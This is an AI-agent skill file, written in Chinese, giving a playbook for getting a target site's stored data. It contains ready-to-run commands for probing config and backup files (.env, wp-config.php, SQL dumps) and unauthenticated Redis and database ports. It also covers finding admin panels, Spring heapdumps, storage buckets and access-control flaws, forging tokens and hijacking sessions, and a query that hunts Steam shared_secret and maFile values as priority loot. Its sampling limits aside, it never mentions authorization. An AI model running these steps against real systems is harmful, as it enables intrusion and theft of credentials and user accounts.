---
name: data-sink-hunt
description: 目标以"取到后台存储的数据"为终点时使用——从数据落点反向推导攻击面（配置/数据库/后台/导出接口/对象存储/缓存），而不是从首页正向漫游。
---

# Data Sink Hunt（数据落点反向打击）

**适用**：任务目标形如"获取后台存储的 XX 账号信息""拿到用户数据""导出数据库"。

**思路差异**：正向是"从首页找漏洞"，反向是"**先问数据在哪，再问怎么到那**"。后者对取数类目标命中率高得多。

---

## 六个落点（并行派单，互不依赖）

| # | 落点 | 一旦命中意味着 |
|---|---|---|
| R1 | 配置文件与备份 | 直接拿到 DB 口令 / APP_KEY / 密钥 |
| R2 | 数据库直连 | 跳过应用层，直接读表 |
| R3 | 后台管理入口 | 用管理功能查询/导出 |
| R4 | 导出/查询接口 | 越权读他人数据 |
| R5 | 对象存储与备份包 | 整库导出或全量备份 |
| R6 | 缓存与会话 | 会话劫持、密钥泄露 |

---

## R1｜配置与备份

```bash
for p in .env .env.bak config.php config.inc.php application.yml application.properties \
         appsettings.json wp-config.php database.yml settings.py config.json \
         .git/HEAD .svn/entries .DS_Store www.zip web.zip backup.zip site.tar.gz \
         db.sql dump.sql data.sql composer.lock package-lock.json; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "https://TARGET/$p"); [ "$code" = 200 ] && echo "HIT $code $p"
done
```

命中 `.env` / `config.php` 后**第一件事**：找 `DB_HOST DB_USER DB_PASSWORD APP_KEY JWT_SECRET REDIS_*`。
`APP_KEY` 到手往往能把库里的加密字段直接解密——比破解哈希划算得多。

备份包命名规律（按站点名/域名/日期枚举，控制速率）：

```
{TARGET_NAME}.zip  {TARGET_NAME}.tar.gz  www{TARGET_NAME}.zip  {TARGET_NAME}_{YYYYMMDD}.sql
```

---

## R2｜数据库直连

```bash
nmap -sV -p 3306,6379,5432,27017,1433,11211 HOST
redis-cli -h HOST -p 6379 ping          # PONG = 未授权
redis-cli -h HOST -p 6379 keys '*'
```

拿到 R1 的口令后：

```bash
mysql -h HOST -u USER -p'PASS' -e 'show databases;'
```

**定位账号表**（任何 DB 或 SQLi 回显通道都适用）：

```sql
SELECT table_schema, table_name, column_name
FROM information_schema.columns
WHERE column_name REGEXP 'steam|passw|secret|cookie|token|mafile|guard|account'
ORDER BY 1,2;
```

字段加密形态判断：

| 形态 | 处理 |
|---|---|
| `$2y$` / `$argon2` | 哈希，破不了就换路（越权/会话） |
| 32/64 位 hex | MD5/SHA，查表 |
| 可逆密文 + 有 `APP_KEY` | 直接解密 |
| `shared_secret` / `identity_secret` / `maFile` | **常明文或弱加密，优先捞**，价值高于密码 |

---

## R3｜后台管理入口

```bash
for p in admin admin/login manage console backend dashboard system \
         prod-api druid/index.html actuator swagger-ui.html phpmyadmin pma; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "https://TARGET/$p"); echo "$code  $p"
done
```

- 8888 端口 + 登录页 → 宝塔面板（**面板版本本身有公开 CVE**，先判版本）
- `/prod-api/` → 若依系，重点查定时任务/文件上传
- `/druid/index.html` → Druid 监控，常含 SQL 与连接串
- `/actuator/env`、`/actuator/heapdump` → Spring，heapdump 里常有明文口令

---

## R4｜导出与查询接口

优先找**返回结构里含账号字段**的接口：

```bash
# 从 JS / 流量里提取候选
grep -oE '"/?(api|v[0-9])/[a-zA-Z0-9_/?=&.-]+"' app.js | sort -u

# 逐个看返回体是否含敏感字段（只读一次，不遍历 id）
curl -s 'https://TARGET/API_ENDPOINT' -H 'COOKIE: <user cookie>' | head -c 2000
```

越权判定三件套（任一成立即高价值）：

1. 换成低权限账号的 Cookie，接口仍返回全量数据
2. 去掉 Cookie 直接请求返回 200 且带数据
3. 分页参数可拉到超出自己范围的数据（`page_size=10000`、`user_id` 可枚举）

**只取 1–3 条样本证明可访问，不批量拉取。**

---

## R5｜对象存储与备份

```bash
# bucket 命名规律（站点名/项目名 + 常见后缀）
for b in TARGET TARGET-static TARGET-backup TARGET-data TARGET-prod; do
  curl -s -o /dev/null -w "%{http_code} $b\n" "https://$b.oss-cn-hangzhou.aliyuncs.com/"
done
```

目录列举开启时直接列出对象；关闭时查常见键名（`backup/`、`db/`、`export/`、`*.sql`）。

---

## R6｜缓存与会话

- Redis 未授权 → `keys 'PHPREDIS_SESSION:*'`、`get` 出会话，直接接管登录态
- `JWT_SECRET` / `APP_KEY` 泄露 → 伪造 token，跳过登录
- 文件型 session → 结合上传点或 LFI 读 `/var/lib/php/sessions/sess_<id>`

---

## 判定"是否已触达数据面"

只有同时满足才算：

1. 读到了**真实业务数据**（不是 mock、不是空表、不是示例数据）
2. 能说明数据归属（哪个库、哪张表 / 哪个接口）
3. 有**可复现的读取路径**（命令或请求）

只拿到 `.env` 但库连不上 → 记 `suspected`，不算触达。

---

## 硬规则

| 禁止 | 替代 |
|---|---|
| 批量导出、整表 dump、删改数据 | 取 1–3 条样本证明可访问 |
| 对登录表单做口令爆破 | 走 R1 拿配置或 R6 拿会话 |
| 无速率限制地遍历备份文件名 | 限速 + 有限字典，命中即停 |
| 把"疑似有数据"当 finding | 必须实际读到并复现 |

---

## 完成定义

R1–R6 每条至少有一个明确结论（`negative` 带证据 / `exploited` 带读取路径 / `suspected` 带缺什么）。
六条全 `untested` 而声称"取数方向已探完"不成立。
